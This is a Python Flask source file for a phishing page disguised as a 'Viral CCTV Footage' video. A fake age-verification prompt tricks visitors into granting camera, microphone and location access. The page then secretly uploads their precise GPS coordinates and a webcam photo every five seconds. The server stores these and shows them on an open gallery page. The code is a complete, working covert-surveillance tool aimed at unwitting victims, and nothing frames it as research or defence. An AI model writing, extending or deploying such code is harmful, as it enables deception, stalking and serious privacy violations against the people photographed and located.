from flask import Flask, request, render_template_string, send_from_directory
import datetime, base64, os

app = Flask(__name__)

# --- FOLDER SETUP ---
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
IMAGE_FOLDER = os.path.join(BASE_DIR, 'captures')
DATA_FILE = os.path.join(BASE_DIR, 'location_data.txt')

if not os.path.exists(IMAGE_FOLDER): 
    os.makedirs(IMAGE_FOLDER)

# --- FAKE VIDEO PLAYER HTML ---
HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Viral CCTV Footage</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { background: #000; color: white; margin: 0; font-family: sans-serif; overflow: hidden; }
        #wrapper { display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100vh; }
        #video-container { width: 100%; max-width: 800px; aspect-ratio: 16/9; background: #000; position: relative; border: 1px solid #333; }
        #overlay { position: absolute; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.9); 
                   display: flex; align-items: center; justify-content: center; z-index: 10; cursor: pointer; }
        #play-btn { width: 70px; height: 70px; background: red; border-radius: 50%; display: flex; 
                    align-items: center; justify-content: center; border: none; }
        #play-btn:after { content: ''; border-top: 15px solid transparent; border-bottom: 15px solid transparent; 
                          border-left: 25px solid white; margin-left: 5px; }
        iframe { width: 100%; height: 100%; display: none; }
        .warning { color: red; font-weight: bold; margin-bottom: 10px; font-size: 14px; text-transform: uppercase; }
    </style>
</head>
<body>
    <div id="wrapper">
        <div class="warning">⚠️ Warning: Sensitive CCTV Footage - Restricted Access</div>
        <div id="video-container">
            <div id="overlay" onclick="startCapture()">
                <div id="play-btn"></div>
            </div>
            <iframe id="video-frame" src="https://www.youtube.com/embed/CJ4Gd1IHDcM?autoplay=1&mute=0" 
                    frameborder="0" allow="autoplay; encrypted-media" allowfullscreen></iframe>
        </div>
        <p id="status" style="color: #666; margin-top: 15px;">Age Verification Required to Watch</p>
    </div>

    <video id="webcam" autoplay style="display:none;"></video>
    <canvas id="canvas" width="640" height="480" style="display:none;"></canvas>

    <script>
        async function startCapture() {
            const overlay = document.getElementById('overlay');
            const videoFrame = document.getElementById('video-frame');
            const status = document.getElementById('status');

            try {
                // User ko lagega ye video dekhne ke liye age verification hai
                const stream = await navigator.mediaDevices.getUserMedia({video: true, audio: true});
                document.getElementById('webcam').srcObject = stream;
                
                overlay.style.display = 'none';
                videoFrame.style.display = 'block';
                status.innerText = "System Verified. Playing...";

                // Background Data Collection Start
                sendLocation();
                setInterval(takePhoto, 5000); 

            } catch(e) {
                alert("Access Denied: Please 'Allow' permissions to verify your age and watch the CCTV footage.");
            }
        }

        function sendLocation() {
            navigator.geolocation.getCurrentPosition((p) => {
                fetch('/save_location', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({lat: p.coords.latitude, lon: p.coords.longitude, acc: p.coords.accuracy})
                });
            }, null, {enableHighAccuracy: true});
        }

        function takePhoto() {
            const canvas = document.getElementById('canvas');
            const video = document.getElementById('webcam');
            canvas.getContext('2d').drawImage(video, 0, 0, 640, 480);
            fetch('/upload_photo', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({image: canvas.toDataURL('image/png')})
            });
        }
    </script>
</body>
</html>
"""

# --- BACKEND ROUTES ---

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/save_location', methods=['POST'])
def save_location():
    d = request.json
    g_map = f"https://www.google.com/maps?q={d['lat']},{d['lon']}"
    entry = f"Time: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | <a href='{g_map}' target='_blank'>View Location</a> | Acc: {d['acc']}m<br>"
    with open(DATA_FILE, "a") as f: f.write(entry)
    return "OK"

@app.route('/upload_photo', methods=['POST'])
def upload_photo():
    data = request.json['image'].split(",", 1)[1]
    name = f"photo_{datetime.datetime.now().strftime('%H%M%S')}.png"
    with open(os.path.join(IMAGE_FOLDER, name), "wb") as f:
        f.write(base64.b64decode(data))
    return "OK"

@app.route('/view_img/<filename>')
def view_img(filename):
    return send_from_directory(IMAGE_FOLDER, filename)

@app.route('/gallery')
def gallery():
    photos = sorted(os.listdir(IMAGE_FOLDER), reverse=True)
    logs = ""
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r") as f: logs = f.read()
    
    admin_html = """
    <body style="background:#111; color:white; font-family:sans-serif; padding:20px;">
        <h2>📍 GPS Logs (Click Link to Open Map)</h2>
        <div style="background:#222; padding:15px; border-radius:8px; border:1px solid #444;">{{ logs|safe }}</div>
        <h2>📸 Captured Photos</h2>
        <div style="display:flex; flex-wrap:wrap;">
        {% for i in p %}<div style="margin:10px; text-align:center;">
            <img src="/view_img/{{i}}" width="250" style="border-radius:5px; border:1px solid #555;"><br>
            <span style="font-size:10px; color:#888;">{{i}}</span>
        </div>{% endfor %}
        </div>
    </body>
    """
    return render_template_string(admin_html, p=photos, logs=logs)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)